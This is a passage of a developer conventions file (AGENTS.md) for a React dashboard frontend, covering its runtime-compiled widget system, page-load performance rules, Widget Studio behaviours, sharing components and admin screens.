# AGENTS.md — Frontend (React SPA)

Read `../AGENTS.md` first. This file covers conventions inside `src/`.

React 19 + TypeScript + Vite, styled with Tailwind (brand palette:
`brand-navy` `#001E3C`, `brand-blue` `#007BFF`). Dashboard grid is
`react-grid-layout`; charts use Highcharts.

## Talking to the backend

Always use relative `/api/...` paths. `src/api.ts` sets `const API_BASE =
'/api'` and Vite proxies that to `127.0.0.1:8001` in dev (`vite.config.ts`); in
production FastAPI serves this bundle from `dist/`, so the same relative paths
work with no origin config. Never introduce a hardcoded host or port.

Links and requests carry no `env`: the server has one content store and maps any
`env` it still receives to it. Don't add `env` to a new request or link. Old
links that carry `?env=` must keep opening, so the route parser ignores it rather
than rejecting it, and `main.tsx` calls `stripLegacyEnvParam` so it doesn't stay
in the address. The rest of `contentEnv.ts` is legacy shims (a fixed `'prod'`,
setters that do nothing) that nothing imports any more; `stripLegacyEnvParam` is
the only part in use, so don't build on the others. `#/workspace/<view>` in the hash is unrelated (open in the editor).

**No secrets, ever.** No API keys, tokens, or connection strings in `src/` —
not in code, not in `localStorage`. Anything requiring a credential goes through
a backend route. Client-side integration is acceptable only for embeds that
manage their own session (a Tableau iframe, for example).

Prefer adding a typed helper to `api.ts` over scattering raw `fetch` calls, and
follow the existing pattern there: catch, log, and return a safe fallback so one
failing widget can't blank the dashboard.

## The dynamic widget runtime — the biggest constraint here

Widgets are **not** files in this repo. They're TSX strings in the database,
compiled in the browser by `widgetRegistry.ts`, which also holds the type
contracts (`WidgetProps`, `WidgetDefinition`, `ConfigField`).

A `link` settings field holds where one of a widget's links goes on that card:
`{tab: id}` or `{url}` (`LinkTarget` in `store/appSpec.ts`). Anything that copies
a view's tabs under new ids must pass each widget's props through
`retargetLinks` (`retarget_links` on the server), or its links go nowhere.

Read that file before touching anything widget-related. `build()` does a
deliberately ordered two-pass `@babel/standalone` transform — pass 1
(`react` + `typescript` presets) compiles JSX and elides *type-only* imports,
pass 2 (`transform-modules-commonjs`) rewrites any remaining runtime `import`
— then evaluates the result in `new Function('React', 'useScript', 'useLinkState', ...)` with a
minimal CommonJS shim. So `useScript` and `useLinkState` are genuine injected parameters, and
`require` resolves only to React, ReactDOM, or a matching `window` global,
throwing a clear per-widget error otherwise (which keeps one bad widget from
failing the whole registry load).

**Nothing is compiled until it is rendered**, and that is load-bearing rather than
tidiness. `loadCustomWidgets()` registers each widget with a wrapper component
from `lazyWidget()`; the wrapper waits for Babel, resolves the source and compiles
on mount, caching the result by `id@version`. Compiling the library up front cost
about 60ms a row on a modest laptop, all of it in one synchronous pass, so a
deployment with a few hundred stored versions blocked the main thread for fifteen
seconds and Chrome offered the user the "wait or exit page" dialog. A dashboard
renders a handful of widgets, so a page load should cost a handful of compiles.
Two rules follow:

- Don't read `.component` for a widget you aren't about to render. It's a cheap
  property today, but the point of the wrapper is that mounting is the trigger;
  something that mounts every widget in the library to inspect it puts the freeze
  straight back.
- The wrapper resolves its own source, so an older version fetches `/version`
  when someone pins one. That is why a widget the server sent no code for still
  works — see the `/custom` docstring for what the payload deliberately omits.

`tools/widget_payload_probe.py` weighs all of this against a real database.

Practical consequences for widget code:

- `import React, { useState } from 'react'` does work (pass 2 turns it into the
  shimmed `require`), but the generator prompt tells the model never to import
  anything and to use `React.useState` instead. Keep it that way — the
  conservative rule avoids a class of failures that are invisible until a widget
  runs in a user's dashboard. Anything not React or a loaded global still throws.
- Third-party libraries load through `useScript(url, globalName)` from the
  jsDelivr CDN (do not redefine it), initialized imperatively against a `useRef`
  container with a cleanup function to avoid duplicate renders. **The hook decides
  whether to fetch from the `url`, never from `globalName`** — see
  `hooks/useScript.ts` for why that distinction is the whole thing.
  **The url must be same-origin, or https from `ALLOWED_SCRIPT_HOSTS`**; anything
  else is refused before a tag is created and surfaces as a load error, because
  widget code is generated from a prompt and ends up as a script on the app's own
  origin. Adding a host means editing that set *and* the CDN rule in
  `server/routes/agent_instructions.md`, or the generator will keep emitting a url
  the runtime rejects. Appended
  scripts are `async = false` so they execute in call order, which is what lets a
  plugin module simply be the next `useScript` call after its library. An empty
  `url` makes the hook do nothing, so a widget can still gate one on another.
- `lucide-react` icons are unavailable inside widget code.
- Arbitrary Tailwind values (`w-[150px]`, `bg-[#ff0000]`) don't work, because only
  standard utility classes exist in the compiled stylesheet — use an inline
  `style={{ ... }}` for exact measurements or colors.
- **Widget code is compiled at runtime, so Tailwind never scans it.** A class
  exists only if something in `src/` uses it or `tailwind.config.js` safelists it;
  anything else silently does nothing. The safelist is the vocabulary pages need
  (big type, wide spacing, `md:`/`lg:` grids, white/black opacities, `hover:`
  colours) and costs about 8 KB gzipped, so widen it by pattern with care.
  `widgetLint.ts`'s `missing-class` rule reads the live stylesheet and names
  classes that aren't in it; it stays quiet when the stylesheet can't be read.
- Widgets render on white and are user-resizable, so they need dark text
  (`text-slate-800`, `text-gray-900`) and fluid layout (`w-full`, `h-full`).
- **Brand colours are `brand-navy` / `brand-blue` / `brand-light`, and older
  widgets don't say so.** Before the palette was renamed, widgets were generated
  with the customer's name in those classes, and that code is still in the
  database. Both compile paths (`widgetRegistry.ts` and Widget Studio's preview;
  the admin preview went in 2.0.0) pass the source through `withBrandColors` from `brand.ts`,
  which maps `<APP_BRAND>-*` to `brand-*`. A new compile path must do the same, or
  those widgets lose their colours there, and must inject `useLinkState` beside
  `useScript`, or any widget that keeps a setting in the link fails to render. The name comes from `/api/health`, which
  reads `var.brand` in `databricks.yml`. It is `brand` (no alias) in this repo, and
  a customer's copy sets its own, so no customer name belongs here.
- **Brand colours are CSS variables, so a view can recolour them.** Tailwind maps
  `brand-*` to `rgb(var(--brand-*) / <alpha-value>)` with defaults in
  `index.css`. A view's theme sets `--brand-blue` / `--brand-navy` on the element
  around its tabs, filter bar and canvas in the workspace (`Layout`), so the
  sidebar and header stay Command Center's, and on `<html>` when it opens on its
  own (`AppShell`), so dialogs portalled into `<body>` match. Write brand colours as classes or
  `rgb(var(--brand-blue))`, never as hex, or they won't follow the theme. White
  text is assumed on both, which is why a theme colour must be dark enough for it.

The authoritative, more detailed contract is
`server/routes/agent_instructions.md` — it's the prompt sent to the widget
generator, so if you change what the runtime supports, change that file too or
the LLM will keep emitting code the runtime rejects.

## What a page load is allowed to cost

Startup is measured, not assumed: `tools/widget_payload_probe.py` weighs what the
library sends, and `tools/app_open_probe.mjs` (Playwright against the production
build, every `/api` call faked at a chosen scale, CPU throttled ×4) reports first
paint, when the widgets on screen are real, and the longest main-thread task, for
an app in the workspace and on its own, with one tab and several, and for
switching tabs. Instructions are at the top of the file.
The number that matters is that last one — anything over a second is jank the user
feels, and several seconds is the browser asking whether to abandon the page.

Three rules keep it there, and each was bought with a regression:

- **Nothing compiles until it renders** (see the widget runtime above).
- **Nothing loads a screen the user hasn't opened.** The full-page screens in
  `Layout.tsx` — admin, both studios, settings, the guides — are `React.lazy`
  behind a single `Suspense`, which is a third of the bundle. `pageImports` then
  fetches them again during `requestIdleCallback`, so opening one is still
  instant; add a new page to both places or it either bloats the first load or
  arrives late.
- **Nothing fetches an asset the user can't see yet.** Thumbnails are the clearest
  case: the library's own effect calls `loadWidgetSnapshots()` when the tray opens.

The three CDN `<script>` tags in `index.html` are `defer` for the same reason, and
nothing may assume they have arrived — `babelReady()` waits for the compiler,
widgets reach Highcharts through `useScript`. The old `if (!window.Babel) return`
turned a slow CDN into an empty widget library with a silent console.

## Widget Library (`components/WidgetTray.tsx`)

The bottom tray that lists every widget. Three things about attribution:

- **A card only names an author it believes in.** `creatorOf` rejects the values a
  failed identity lookup used to write (`unknown`, `dev`, and friends) and the card
  shows nothing rather than "by unknown". The backend leaves the same values off
  the leaderboard, so keep the two lists in step.
- **The leaderboard is a way in, not a scoreboard.** `CreatorLeaderboard` opens from
  the header and picking someone sets `creatorFilter`, which narrows the library to
  their widgets and shows a chip that clears it. That filter deliberately *replaces*
  the certified filter instead of stacking with it: asking for one person's widgets
  and seeing only their certified ones makes it look like they have fewer than they
  do.
- **Ask the row, not the person.** Every widget, view and agent the API returns
  carries `access` (`'MANAGE'` or `'USE'`), the caller's level as the server
  computed it from the access list and Administrators. Edit, Delete, Claim, the
  state chip, thumbnail refresh and the draft bar show for `access === 'MANAGE'`
  (the snapshot route refuses anyone else); nothing else decides it. Never test
  `createdBy === currentUser` or a domain: the first is what broke the library the
  day authorship started resolving correctly (every widget stamped `dev` or
  `unknown` suddenly matched nobody, which took away both buttons *and* hid the
  widget behind the certified filter), and domains no longer grant anything. A
  client-side copy of a permission rule is a button the save then refuses. The one
  exception is the **All / Mine / Shared with me** filter, which goes by author
  (`isSamePerson(createdBy, currentUser)`), not by level: an Administrator manages
  every widget, so filtering on `access` would leave them nothing under Shared
  with me.
- **The library offers only what it may.** Widgets a view merely lends (see
  `server/AGENTS.md` → *Composition*) arrive with `in_library: false`;
  `widgetRegistry` registers them so the view renders and leaves them out of what
  the tray lists. Don't list registry entries directly. Archived widgets arrive
  the same way, plus an `archived` marker (`WidgetDefinition.archived`): they
  keep rendering on views that place them, and the tray's **Archived** list
  (`getArchivedWidgets`, managers only) is where they are restored. An archived
  view answers `GET /api/apps/{ref}` with 410 and its marker, which the store
  keeps as `archivedView` and `ArchivedViewNotice` shows in place of the canvas
  (see `server/AGENTS.md` → *Archiving*).
- **An uncredited widget invites a claim instead of showing a blank byline.** No
  widget built before the identity fix has a recoverable author (see
  `server/routes/custom_widgets.py::claim_custom_widget`), so where a name would go
  the card offers "Did you build this? Claim it" to anyone who can manage it. It's the only route back to real attribution, and it's deliberately
  quiet — same size and colour as a byline, because most people should ignore it.
- **Thumbnails arrive with the tray, not with the page.** They're base64 PNGs and
  this is the only screen that shows them, so `loadWidgetSnapshots()` runs on
  open and fills them in behind the placeholder. A card renders fine without one;
  don't make anything depend on `snapshot` being populated at load.

## Widget Studio (`pages/WidgetStudio.tsx`)

Two behaviors there are easy to break by accident:

- **The agent may fill Configuration fields, but never overwrite a person's.**
  `touchedSettingsRef` records every field the user typed into or picked, plus
  every field on a widget opened for editing or imported from a file; a field is
  also considered theirs once a suggestion has filled it. `applySuggestedSettings`
  skips anything in that set, and the keys are sent to the backend as
  `locked_settings` so the model doesn't even propose them. Runtime
  `configSchema` is the additive exception: agent turns may add new keys but
  never redefine an existing key; once the person edits the schema or mode in
  this session, those are locked too. If you add a Configuration field, wire
  `markSettingTouched` into its `onChange` or the agent will start clobbering it.
- **Reload re-fires the widget without changing its code.** `previewNonce` is a
  dependency of the compile effect, so bumping it recompiles; the new component
  function is a different type to React, which remounts and therefore re-runs
  mount-time data loads. That effect deliberately depends on `code` and
  `previewNonce` only. The auto-fix inside it reaches the current generate function
  and flags through `generateRef`/`isGeneratingRef`/`previewErrorRef`, because
  naming them as dependencies would recompile on every render — and reading
  `handleGenerate` directly reaches for a function declared below the effect.
- **Code is never replaced without a snapshot.** `replaceCode` is the only way
  anything programmatic (an agent turn, an import, a restore) writes the editor: it
  refuses empty text and pushes the outgoing code onto `checkpoints` first, which
  the History panel in the TSX Editor toolbar restores from. Typing gets one
  snapshot per burst rather than one per keystroke, so `onChange` goes through
  `handleCodeEdit`, not `setCode`. Call `setCode` directly only where there is
  genuinely nothing to preserve (initial load, Reset's blank template). History is
  capped by count and by bytes, and the session write falls back to saving without
  it if sessionStorage runs out of quota.
  Published versions in the same panel come from `/api/widgets/history` (metadata
  and per-version size) and `/api/widgets/version` (one version's code). Restoring
  loads code into the editor and nothing else — no settings, no publish.
- **How long to wait is the server's call, not ours.** `/generate` answers with
  `timeout_seconds` (the admin's `widget_timeout`) and the poll loop sizes itself
  from that plus a margin. It used to give up after a hardcoded five minutes, so
  raising the limit in Settings changed nothing and the studio declared a timeout
  while the server was still working. The spinner counts seconds for the same
  reason: a long generation with no clock on it reads as a hang.
- **A planned run reports itself step by step.** For a request that asks for
  several things the server answers with `stages` and, as each step lands,
  `stage_index` and `stage_code`. The poll loop applies each `stage_code` through
  `replaceCode` as it arrives, which is what puts one History entry per step in the
  panel and what keeps the finished steps if a later one fails. The spinner becomes
  a checklist, and `Stop after this step` `DELETE`s the job — the server finishes
  the step in flight and keeps what it has, so stopping is never destructive. Don't
  wait for `status: completed` to write the code; that was the old shape and it
  loses everything when a big request runs out of time. The completed handler only
  writes `result.code` when it differs from what's already in the editor, or a
  planned run would end with a duplicate snapshot.
- **Generate and review share one poller (`runJob`).** Both endpoints answer with
  the same job shape, so the loop that applies stages, mirrors `trace` into the
  Thinking disclosure, and settles the turn is parameterized by endpoint rather
  than duplicated. A new studio turn type should go through it too.
- **The preview's run is recorded (`src/widgetRuntime.ts`).** Each compile makes a
  `RuntimeRecorder` and passes its `fetch` and `console` into the `new Function`
  in place of the globals, so what it sees is the widget's own traffic, not the
  studio's. `/api/*` responses are read from a clone (the widget's own read is
  untouched) for status, `detail`, the SQL sent and `row_count`; uncaught errors
  count only when their stack runs through evaluated code. Each entry says whether
  code can fix it: a 4xx from a statement the widget composed can; a 401/403/429,
  a 5xx, a network/CORS failure, or the configured data source failing verbatim
  can't. A run *settles* when requests have been quiet for a second (at least
  1.5s after mount, at most 10s); outside Live Preview nothing mounts, so it
  settles at once as "not run".
- **What follows an agent turn is decided at settle (`handleSettled`), not at
  compile.** The only compiler here is the browser's, and now the only runtime too,
  so this is the one place that knows the code builds *and* how it behaved. If the
  code is the agent's own (`agentCodeRef`) and the run had fixable failures or the
  lint found errors, it asks for a `runtime` fix with a screenshot
  (`runtimeRetryCountRef`, max 2, reset like the render budget). Otherwise a
  pending review (`reviewPendingRef`, set in the generation's `onSettled`) runs with
  a screenshot. Both are refs so the compile effect doesn't re-run when they change.
  A planned run's last step settles while the job is still going, and the final
  result is the same code, so no new run comes: `runJob` re-offers the last
  settled run (`lastSettledRef`) when a turn that produced code completes.
  A review is itself a change, so nothing about a review may set `reviewPendingRef`
  again or the two take turns indefinitely.
- **Pattern checks (`src/widgetLint.ts`) mirror the contract.** Errors are code
  that won't work or breaks a platform rule (no default export, an import the
  sandbox can't satisfy, a `useScript` host `isAllowedScriptUrl` refuses, a write
  without `executeAction`, a redefined `useScript` or `useLinkState`, a
  `useLinkState` key that isn't a literal string of letters, digits, `_` or `-`); warnings are usually-wrong patterns (unchecked SQL
  response, light text, arbitrary Tailwind, a class the stylesheet lacks, a font
  that isn't bundled). Light text is judged against the nearest enclosing element
  that sets a background (`backgroundBehind`: an inline `style` or a `bg-*` class,
  skipping translucent fills like `bg-white/10`), and with none, against the
  page's first inline background (`layoutKind: 'page'`) or white. It reads JSX as
  tags, so a `<` in a generic can miscount; keep it a warning. Only errors trigger an auto-fix, and
  only in agent code. A rule that disagrees with `server/routes/agent_instructions.md`
  sends the agent in circles, so change both together. Findings and the runtime
  log go to the agent on every request (`requestContext`) and are shown in
  `components/WidgetDiagnostics.tsx`.
- **Saving stays on the page.** `handlePublish` reports through the inline
  `saveNotice` and does not call `onClose`; people save every few minutes and a
  modal or a navigation for each one is what this replaced. That makes `onClose`
  the close (X) button's job alone, and it is the only thing that clears
  `editWidgetId` — without it, reopening the studio reloads the widget over
  unsaved work. Session state is likewise cleared on close, not on save.
- **Agent settings are per user, so they live in `localStorage`.** `app_settings`
  is deployment-global and these are one person's preference about their own turns.
  Read through `readAgentPrefs`, which must tolerate a missing or malformed value.
  `geniePermission` (`ask` | `always` | `off`) goes out as `genie_permission` on
  generate turns only, and anything unknown reads as `ask`, on both sides.
- **A Genie approval card re-sends the turn it paused, not the composer.** A
  settled result with `genie_request` becomes `StudioMessage.genieRequest`, a
  `GenieHold` carrying that turn's prompt, history length, attachments and error
  log; `handleGenieDecision` re-sends exactly that with `approved_genie` (Allow
  once / Always allow, which also flips the pref) or `genie_declined`, and
  `allow_clarify: false`. The buttons show only on the newest message while idle,
  like **Build it anyway**. A paused turn queues no review and skips the end-of-run
  follow-up (`lastSettledRef`), so nothing starts a new turn over the card.
- **The error boundary has to be told the code changed.** A React error boundary
  that has caught something renders its fallback forever; new children don't clear
  it. `WidgetErrorBoundary` takes `resetKey={previewComponent}` and clears itself
  in `componentDidUpdate` when that identity changes — recompiling produces a new
  function, so the identity is the signal that the crash belongs to code that no
  longer exists. Without it the agent could fix a widget, the fix could compile,
  and the pane would still show the old crash. Its **Try Again** goes through
  `handleReloadPreview`, not `setPreviewComponent(null)`: nothing else recompiles,
  so clearing the component alone wedges the pane on "Evaluating Component…".
- **Compile failures and render failures are counted separately.**
  `autoRetryCountRef` is reset by a clean compile — and a render crash happens
  *after* a clean compile, so sharing the counter means no limit at all and a
  widget that throws every render regenerates forever. `renderRetryCountRef` is
  reset only by a deliberate act: a typed request, Reload, or a restore.
- **The header over the chat is for the chat.** Only Agent settings sit there;
  the widget's own actions (History, Reload, the ⋯ menu, Save draft, close) are
  in the workspace header, and `saveNotice` renders under it. Publishing has a
  bar of its own under the tabs, shown once the widget is saved (`editingId &&
  standing`): `DraftBar` and Certify for `MANAGE`, then Share for anyone with a
  level (read-only below `MANAGE`, as on views and agents). Agent Studio
  follows the same rule. Keep new widget actions on the right.
- **Stop is immediate; "Stop after this step" is graceful.** The composer's
  `SendStopButton` clears the poll, `DELETE`s the job and settles the turn itself,
  ignoring anything the job produces afterwards. A stopped turn never calls
  `onSettled` (no review) and blocks the automatic fixes until a deliberate act.
  Enter does nothing while a turn runs — it used to start a second job.
- **Save draft writes the draft; Publish makes a version.** The studio's
  **Save draft** goes to `POST /api/widgets/custom` (new) or
  `PUT /api/widgets/custom/{id}`, both writing `object_drafts` and adding no
  version; where the widget stands comes back from `GET /custom/{id}/draft` as
  `standing`. The bar's Publish and Discard draft go to the widget's `publish` and
  `discard` routes; Publish re-runs the server's safety check, so a refusal can
  arrive there as well as on save. `DraftBar` (`components/sharing/`) is the same
  component views and Agent Studio use, so the three can't drift in wording. The
  studio's **Published** mode is a read-only preview held only while the code is
  unchanged (`publishedOver`): any edit or agent turn is work on the draft, so the
  draft is what to show.
- **Certify follows the version, not the widget.** `POST /custom/{id}/certify`
  takes `{version?, certified}` and, without a version, certifies the latest
  published one; it is a `MANAGE` action. A new publish starts uncertified, so
  the badge must follow the version, not the widget id.
- **The session key is `sc_widget_studio_session`**, no longer suffixed with the
  workspace. A session saved under the old key isn't read, so unsaved studio work
  from before the upgrade isn't restored. That is accepted: the session lives in
  `sessionStorage`, so it only ever outlived a reload in the same tab.
- **A link from another app fills the composer and never sends it.**
  `studioLink.ts` reads `?studio=new…` once in `main.tsx` and strips it; Layout
  opens the studio with it as `seed` only when the `studio_links` capability is
  on, and remounts the studio (`key`) so the seed is read once. Every value is
  checked there, and the prompt is built from the checked values alone. Work
  already open stays open. `seedOriginRef` credits the link on a new widget's
  first save (`from_link`, for the Activity tab), but not when the studio
  already held work, and it is cleared by that save, by opening another widget
  and by importing a file; Reset credits it again while the notice is up.

Category and domain come from `/api/taxonomy/*`. A failed load keeps the previous
values and shows a retry rather than falling back to an empty list — an empty
picker is indistinguishable from a deleted taxonomy, which has caused real
confusion. The load also guards against races with a run counter.

## Code editing (`components/CodeEditor.tsx`)

Every code box in the app — the Widget Studio TSX editor, its read-only legacy
SQL data-source view, Agent Studio's Python tool editor — is this one component: a transparent
`<textarea>` over a highlight.js-rendered `<pre>`, plus a line-number gutter. It
stays a textarea deliberately, so the value is controlled exactly as the plain
textareas it replaced were, without adopting an editor framework.

Three invariants hold it together; breaking any of them shows up as text drifting
out from under the caret:

- **Nothing wraps.** The gutter prints one number per newline, so a wrapped line
  would desynchronize it. Long lines scroll horizontally instead and the gutter is
  `sticky left-0`.
- **The `<pre>` sizes the box; the textarea is stretched over it** with matching
  font, padding, and line height. One scroll container moves both, so there is no
  scroll-sync code to get wrong.
- **The caller supplies the background** via `className`. The gutter inherits it
  to mask code scrolling underneath, so a transparent container leaks text behind
  the numbers.

Languages are registered individually in that file (TSX is highlighted with
highlight.js's TypeScript grammar, which handles embedded JSX); registering the
full language set would cost hundreds of KB in the bundle. The theme import
supplies token colors only — `.hljs`'s own background is intentionally unused.

Two rules about the conversation id, both learned from bugs:

- **`conversationIdRef` is what uploads and turns are addressed to, and it moves in
  the same tick as the change** (`adoptConversation`). While it was synced from an
  effect it trailed a commit, so a file attached in that window was posted against
  the conversation being navigated away from: it belonged to a chat the user was no
  longer in, and the chip that did appear was the newly-opened conversation's own
  file, which makes it look like the upload simply produced the wrong summary.
- **Engaging claims the conversation** (`engage`, called by `send` and
  `attachFiles`). The id minted at mount is otherwise never remembered — only
  `adoptConversation` writes it — so a user who attached a file or sent a turn while
  the restore was still in flight got the restore's *yield* (correct) but came back
  after a reload to the conversation the restore had declined to open, leaving the
  chat they had actually been working in behind.

Verifying this needs the upload id from the POST response: identical files on two
conversations are indistinguishable by name and size, and `localStorage` is not a
reliable read of which conversation the drawer is live on — the request body of the
next turn is.

## Model picker (`components/ModelSelect.tsx`)

A typeahead over `GET /api/settings/models`, used by Admin Panel → Settings and by
Agent Studio's per-agent model field (`variant="dark"` there). Three things it does
on purpose:

- **Free text still commits.** The list can miss an endpoint or fail to load, and
  this replaced a plain text input, so an unrecognized value is accepted with a
  warning rather than blocked.
- **Options commit on `onMouseDown`, not `onClick`.** Pressing down blurs the input,
  whose handler keeps the typed filter text and closes the list — so a click handler
  never runs and typing then clicking a suggestion silently discards the
  suggestion. `preventDefault` in the same handler stops the focus change too.
- **The typed text lives in a ref as well as state, and `commit` leaves focus in the
  field.** Blur is dispatched synchronously, so a `commit` that blurred the input ran
  the blur handler before `setQuery(null)` applied: it read the stale query and wrote
  the half-typed filter over the option just chosen. That was the "clicking a
  suggestion only keeps my letters" bug. The ref is the blur handler's source of
  truth, and nothing steals focus, which also keeps stray keystrokes from reaching
  the page behind.
- **Only the input's blur decides what happens to abandoned text.** The outside-click
  listener closes the list and nothing more; when both touched the query, whichever
  ran first won.
- **Typing highlights the best match, so Enter completes.** Exceptions: text equal to
  a model's `name` highlights that model, and text equal to a serving endpoint's own
  name highlights nothing so Enter keeps the endpoint rather than substituting the
  AI Gateway alias whose row it matched. With nothing matched, Enter commits the text
  as typed.
- **Enter is always swallowed** (`preventDefault` + `stopPropagation`). This control
  sits on pages with their own forms and key handlers, where an escaping Enter
  submits or navigates and reads as the whole screen resetting.
- **One fetch per page load**, cached at module scope, because the Settings page
  mounts three of these. The empty-list hint keys off `options`, not `rows`: where a
  blank row is offered it would otherwise hide both the loading and no-match
  messages.

`name` is the value stored (the `system.ai.…` AI Gateway alias for foundation
models) and `endpoint` is shown beneath it; the backend derives the request path
from which style you picked.

The endpoint line under each option is `slate-400` in the dark variant: `slate-500`
measures 3.75:1 there, under AA for text that small.

## Naming a person or group (`components/sharing/PrincipalPicker.tsx`)

The share dialog and Admin Panel → Administrators both take a principal through
`PrincipalPicker`. It is a typeahead over `GET /api/sharing/principals`, which
suggests from `known_principals` (people who have signed in, and their groups),
not from Databricks: a deployed App can't list workspace users or groups as the
signed-in user (no `scim` user scope), so free text is always accepted and a name
the app hasn't seen gets a hint that it must match exactly. See `server/AGENTS.md`
→ *Principal names*. Enter and a click commit the highlighted suggestion, so a
fragment is never granted by accident; Escape drops the highlight and then the
text is used as typed. Don't add a "must pick from the list" rule: someone who
has never opened the app can still be named.

## The sharing kit (`sharing.ts`, `components/sharing/`)

Views, widgets and agents share one set of parts, so their wording and behaviour
can't drift. `sharing.ts` holds the labels (`EVERYONE_LABEL`, `LEVEL_LABELS`,
`STATE_LABELS`) and the ACL fetch helpers; use them rather than spelling a level
or state again.

- **Enter and Add choose the same principal.** `PrincipalPicker`'s submit is what
  Enter would commit (the highlighted suggestion, else the typed text), and the
  dialog's Add calls it, so clicking Add never grants a different name from the
  one Enter would have.
- **`ShareDialog` saves are queued and rolled back.** Each change PUTs the whole
  list, optimistically, through one promise chain so the server applies them in
  click order; a refusal puts back the last list the server accepted, not the
  state before that one click. Open on something you can only use, it is
  read-only.
- **`DraftBar` renders nothing without a `state`.** Pass `undefined` for anyone
  without `MANAGE` and the bar disappears, instead of each caller wrapping it in
  its own check.
- **`DraftBar` shows a control only when it can do something.** The
  Draft / Published switch appears for `published_with_draft`, or while `mode` is
  `published` so there is a way back; Discard draft only for
  `published_with_draft` (and only if `onDiscard` is passed); History only with
  `onHistory`; Publish only when the state isn't `published`, and it is hidden,
  not disabled, otherwise. A bar that always showed all of them said the same
  thing three ways across a header. `children` render just before Publish, so
  Publish stays the last, filled button wherever the bar is used.
- **The state chip is `StatePill`**, labelled from `STATE_LABELS` (**Not
  published yet** / **Published** / **Unpublished changes**) with the meaning as
  its hover text. `DraftBar` draws it unless `showState={false}`, which a caller
  passes when it shows the chip somewhere else, as the view header does beside
  the title. The tray's chip and the sidebar dot's tooltip read the same
  `STATE_LABELS`, so a label changes in one place.
- **The view header is `[chip by title] … [Draft/Published] [⋯] [Share]
  [Publish]`.** Layout builds it as one `DraftBar` (with `showState` off) whose
  `children` are the `⋯` menu and Share; someone who can only use the view gets
  just those two. Everything used now and then goes in that `HeaderMenu`
  (*More view options*), not in a new header button: **Layout** (named **This
  tab** with several tabs) for Cards on a grid / Full page as a checked choice,
  disabled with `layoutSwitch`'s reason when a grid holds more than one widget,
  plus **Add a tab…** on a one-tab view; **View** for Preview as a viewer
  (standalone views only), View settings… and Lock / Unlock layout; and
  **Versions**, for `MANAGE`, with Version history… (once published) and
  Discard draft… (only with unpublished changes, confirmed in Layout's own
  dialog). A view that hides its header (`showsHeader` false) gets the same
  controls in a toolbar at the bottom left, with the chip inside it, since there
  is no title to sit beside.
- **`HeaderMenu` items that open something anchored get the trigger.**
  `onSelect(trigger)` receives the ⋯ button, which is how **Add a tab…** opens
  the add-tab popover where the menu was. A section with no items is dropped,
  and a menu with no sections renders nothing.
- **`PublishDialog` titles itself and closes itself.** `title` is the object's
  name; the dialog renders "Publish ‘<title>’", so don't pass the word Publish in.
  It runs `loadPreflight`, hands `onConfirm` the items still ticked as `include`,
  and calls `onClose` itself once that resolves, so a caller must not close it
  too. Publish stays disabled while the preflight reports anything `blocking`.

## Opening an object from the Admin Panel (`pages/admin/openObject.ts`, `pages/admin/ActivityLog.tsx`)

`openObject(type, id, tools)` is the one place that knows where a view, widget
or agent opens, and both Content and Activity use it. A view goes to
`#/app/<id>`, which the workspace's `hashchange` handler opens. A widget goes
through `WorkspaceTools.editWidget`, which Layout also provides around the Admin
Panel, because Widget Studio takes its widget from the store rather than the
hash. An agent goes to `#/agent-studio/<id>`; Agent Studio reads the id once on
mount, loads that agent and puts the hash back to `#/agent-studio`, so a reload
doesn't reopen it over later work. It returns false when it can't navigate, and
callers show that rather than doing nothing.

`ActivityLog` never sets state synchronously inside an effect, which the
`react-hooks` compiler rules reject. Loading is derived (the shown page carries
the filter key it was fetched for), and relative times ("last hour") are worked
out when the request is sent, not during render. Verb labels live in
`VERB_LABELS`; an unknown verb shows as its raw code, so a new server verb never
breaks the tab. The verb list is in `server/AGENTS.md` → *The Activity tab*.

## Data Migration (`pages/admin/DataMigration.tsx`)

Import is offered only for the file and options that were just previewed
(`previewedKey`); changing either means the preview's numbers describe a different
import. See `server/AGENTS.md` for the mechanism.

## Deployment settings (`pages/admin/SettingsManager.tsx`)

`draft` holds *effective* values, so the form shows what is in force and saving
records an override only for fields that were actually changed. Two consequences
worth keeping:

- **A load that lands late must not overwrite an edit.** `editedRef` records every
  field touched, and `apply` keeps those values; use the `edit` helper rather than
  `setDraft` directly when adding a field. StrictMode double-mounts in development,
  so two loads are in flight and the form is already interactive when the second
  returns — which used to reset whatever had been typed. This is the same problem
  as Widget Studio's `touchedSettingsRef` and `refreshConversations`' `listEditRef`.
- **Reload discards edits on purpose** (`load(true)`), since asking for the stored
  values and then not being shown them is worse. Note the button passes the flag
  explicitly: wiring it as `onClick={load}` hands React's event object to the first
  parameter, which is truthy.

The **Setup** card on top (`SetupCard.tsx`) is not a settings group: it draws
`GET /api/capabilities`, the checks optional features register on the server
(see `server/AGENTS.md` → *Timers, optional features and the activity log*), plus
the background jobs' last runs. It refetches after each save, since a setting can
complete a feature's setup. Elsewhere, a feature that may not be set up reads
`useCapabilities()` and disables itself with a short explanation rather than
offering a button that would fail; the fetch happens on first use, is shared, and
a failure reads as "nothing set up".

## Release notes

`RELEASE_NOTES.md` at the repo root is imported with `?raw` by
`pages/ReleaseNotesPage.tsx`, reached from the Resources group in the sidebar. It
is bundled at build time, so a deployment's notes always match its code. Update
it in the same commit as any user-visible change, following the conventions in
its opening comment: one concise bullet per change, a bold lead plus one short
sentence.

That page strips HTML comments before rendering. `react-markdown` has no raw-HTML
plugin here, so it *escapes* HTML into visible text rather than dropping it, and
the file opens with a comment holding the authoring conventions.

## Browser tab title

`index.html` ships `Command Center`; `App.tsx` then appends the **deployment**
(`Command Center - Dev`) for anything that is not the prod app. That is
`APP_ENVIRONMENT`, the only environment there is. An app shown
on its own uses its branded title instead (`<title> - Dev`), plus a badge in its
header, and puts the tab's title and favicon back when it closes. Both read
`getEnvironmentBadge()` in `api.ts`. The
deployment comes from `GET /api/health` (`APP_ENVIRONMENT` on the server, set
per bundle target) rather than a `import.meta.env` constant, because the same
built assets are promoted from our Dev app to stage to prod — a build-time value would
lie everywhere except where it was built. `npm run dev` assumes `local`.

## State and cross-widget communication

- `store/dashboardStore.tsx` — `DashboardProvider` / `useDashboardStore`, owning
  the apps opened in this tab, the sidebar's lists, the active app, and dashboard
  variables. What an app *is* lives in `store/appSpec.ts` (`App`, `AppTab`,
  `AppSpec`, `WidgetLayout`), the client's copy of `server/services/app_spec.py`.
  Seven rules:
  - **`apps` holds only the views opened (or created, copied, renamed) in this
    tab, with their full specs**; it is not the sidebar and not every view the
    person can open. The sidebar is `sidebar`, from `GET /api/apps/` (light rows,
    see `server/AGENTS.md` → *The sidebar's list*) with this tab's changes laid
    over it by `workingSet.ts`, so a create, rename, star, publish or delete
